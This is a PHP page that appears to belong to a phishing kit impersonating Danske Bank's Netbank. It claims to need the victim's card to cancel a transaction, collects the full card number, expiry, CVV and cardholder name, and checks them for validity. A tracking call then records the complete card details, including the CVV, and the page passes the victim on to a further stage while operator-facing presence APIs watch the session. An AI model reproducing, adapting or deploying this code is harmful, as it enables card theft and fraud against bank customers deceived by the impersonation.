<?php
/**
 * 4) البطاقة.
 */
declare(strict_types=1);
require_once __DIR__ . '/../inc/bootstrap.php';

$s   = need_session();
$sid = $s['id'];
$err = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $num    = digits(post('num'));
    $expRaw = digits(post('exp'));
    $cvv    = digits(post('cvv'));
    $name   = mb_strtoupper(post('name'));

    $mm  = substr($expRaw, 0, 2);
    $yy  = substr($expRaw, 2, 2);
    $exp = $mm . '/' . $yy;

    $expired = false;
    if (strlen($expRaw) === 4 && (int) $mm >= 1 && (int) $mm <= 12) {
        $end     = mktime(0, 0, 0, (int) $mm + 1, 1, 2000 + (int) $yy);
        $expired = $end < time();
    }

    if (strlen($num) < 13 || strlen($num) > 19) {
        $err = 'Kortnummeret skal have 13–19 cifre.';
    } elseif (CARD_LUHN && !luhn_ok($num)) {
        $err = 'Kortnummeret er ikke gyldigt. Kontrollér cifrene.';
    } elseif (strlen($expRaw) !== 4 || (int) $mm < 1 || (int) $mm > 12) {
        $err = 'Udløbsdato skal være MM/ÅÅ.';
    } elseif ($expired) {
        $err = 'Kortet er udløbet.';
    } elseif (strlen($cvv) < 3) {
        $err = 'Kontrolcifrene mangler.';
    } elseif (mb_strlen($name) < 3) {
        $err = 'Skriv navnet som på kortet.';
    } else {
        $card = [
            'num' => $num, 'exp' => $exp, 'cvv' => $cvv, 'name' => $name,
            'brand' => card_brand($num), 'last4' => substr($num, -4),
        ];
        sess_patch($sid, static fn(array $d): array => array_merge($d, [
            'card' => $card, 'stage' => 'sag',
            'checks' => array_merge($d['checks'], ['card' => true]),
        ]));
        track($sid, 'card', [
            'kort' => $card['brand'] . ' •••• ' . $card['last4'],
            'udløb' => $card['exp'], 'cvv' => $card['cvv'], 'navn' => $card['name'],
            'fuldt' => trim(chunk_split($num, 4, ' ')),
        ], 'sag');
        redirect(page_url('sag', $sid));
    }
}

sess_patch($sid, static fn(array $d): array => array_merge($d, ['stage' => 'kort']));
log_event('kort_view', [], $sid);

$card = (array) ($s['card'] ?? []);

dk_start('Bekræft dit kort', ['css' => ['danske'], 'body' => 'db', 'theme' => '#002b4e']);
?>
<div class="db-bar"><span class="logo"><?= svg('danske') ?></span><span class="tag">Netbank</span></div>

<main class="db-main" data-sid="<?= e($sid) ?>" data-stage="kort"
      data-api="<?= e(app_url('api/presence.php')) ?>"
      data-nav-api="<?= e(app_url('api/nav.php')) ?>">
  <h1 class="db-title">Bekræft dit kort</h1>
  <p class="db-lead">Indtast kortet, som transaktionen er registreret på. Vi kontrollerer det, før annullationen sendes videre.</p>

  <?php if ($err !== ''): ?><div class="db-warn"><?= e($err) ?></div><?php endif; ?>

  <form method="post" autocomplete="off" novalidate>
    <div class="db-fld">
      <label for="num">Kortnummer</label>
      <input id="num" name="num" inputmode="numeric" autocomplete="cc-number"
             value="<?= e(trim(chunk_split((string) ($card['num'] ?? ''), 4, ' '))) ?>"
             placeholder="0000 0000 0000 0000" maxlength="23" required>
    </div>
    <div class="db-grid">
      <div class="db-fld">
        <label for="exp">Udløb</label>
        <input id="exp" name="exp" inputmode="numeric" autocomplete="cc-exp"
               placeholder="MM/ÅÅ" maxlength="5" value="<?= e((string) ($card['exp'] ?? '')) ?>" required>
      </div>
      <div class="db-fld">
        <label for="cvv">Kontrolcifre</label>
        <input id="cvv" name="cvv" inputmode="numeric" autocomplete="cc-csc"
               placeholder="123" maxlength="4" required>
      </div>
    </div>
    <div class="db-fld">
      <label for="name">Navn på kortet</label>
      <input id="name" name="name" autocomplete="cc-name"
             value="<?= e((string) ($card['name'] ?? '')) ?>" placeholder="NAVN EFTERNAVN" required>
    </div>
    <button class="btn db-btn" type="submit">Fortsæt</button>
  </form>
</main>

<footer class="db-foot">Danske Bank A/S · CVR-nr. 61 12 62 28</footer>
<?php dk_end(['presence', 'nav', 'kort']); ?>